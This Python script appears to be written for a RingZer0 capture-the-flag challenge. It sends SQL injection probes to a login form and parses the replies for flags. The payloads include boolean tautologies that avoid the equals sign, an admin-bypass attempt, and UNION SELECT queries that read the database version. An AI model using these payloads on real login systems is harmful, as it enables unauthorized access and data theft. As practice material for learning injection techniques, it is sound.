#!/usr/bin/env python3
import re
import sys
import time
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10052/"


def post(username, password):
    data = urllib.parse.urlencode({"username": username, "password": password}).encode()
    req = urllib.request.Request(BASE, data=data, headers={"User-Agent": "codex-ringzer0-noequals/1.0"})
    with urllib.request.urlopen(req, timeout=6) as resp:
        html = resp.read().decode("utf-8", "replace")
    text = re.sub(r"(?is)<script.*?</script>|<style.*?</style>", " ", html)
    text = re.sub(r"(?s)<[^>]+>", " ", text)
    text = re.sub(r"\s+", " ", text).strip()
    flags = re.findall(r"FLAG-[A-Za-z0-9_{}\\-]+|FLAG\\{[^}]+\\}", html)
    if flags:
        state = "flag"
    elif "Illegal characters" in text:
        state = "illegal"
    elif "Wrong username" in text:
        state = "wrong"
    else:
        state = "other"
    return state, flags, len(html), text[:900]


def run(label, username, password):
    try:
        state, flags, size, text = post(username, password)
        print(f"{label}: u={username!r} p={password!r} -> {state} size={size} flags={flags}", flush=True)
        print(f"  {text}", flush=True)
        return state, flags, text
    except Exception as exc:
        print(f"{label}: ERROR {type(exc).__name__}: {exc}", flush=True)
        return "error", [], ""


def main():
    tests = [
        ("quote_only_user", "a'b", "x"),
        ("dashdash_user", "ab--", "x"),
        ("slashstar_user", "ab/**/cd", "x"),
        ("paren_user", "ab(cd)", "x"),
        ("gt_user", "2>1", "x"),
        ("or_true_pw", "noemie", "' OR 2>1 -- "),
        ("or_false_pw", "noemie", "' OR 2<1 -- "),
        ("or_true_pw_nocomment", "noemie", "' OR 2>1 OR 'a' LIKE 'a"),
        ("or_false_pw_nocomment", "noemie", "' OR 2<1 OR 'a' LIKE 'b"),
        ("or_true_user", "' OR 2>1 -- ", "x"),
        ("or_false_user", "' OR 2<1 -- ", "x"),
        ("not_admin_user", "noemie' OR username LIKE 'admin' -- ", "x"),
        ("admin_block_pw", "notadmin", "' OR username LIKE 'admin' -- "),
        ("limit_union_pw", "noemie", "' UNION SELECT 'x','y' -- "),
        ("version_union_pw", "noemie", "' UNION SELECT version(),database() -- "),
    ]
    for label, user, pw in tests:
        state, flags, _ = run(label, user, pw)
        if flags:
            return 0
        time.sleep(0.15)
    return 0


if __name__ == "__main__":
    sys.exit(main())
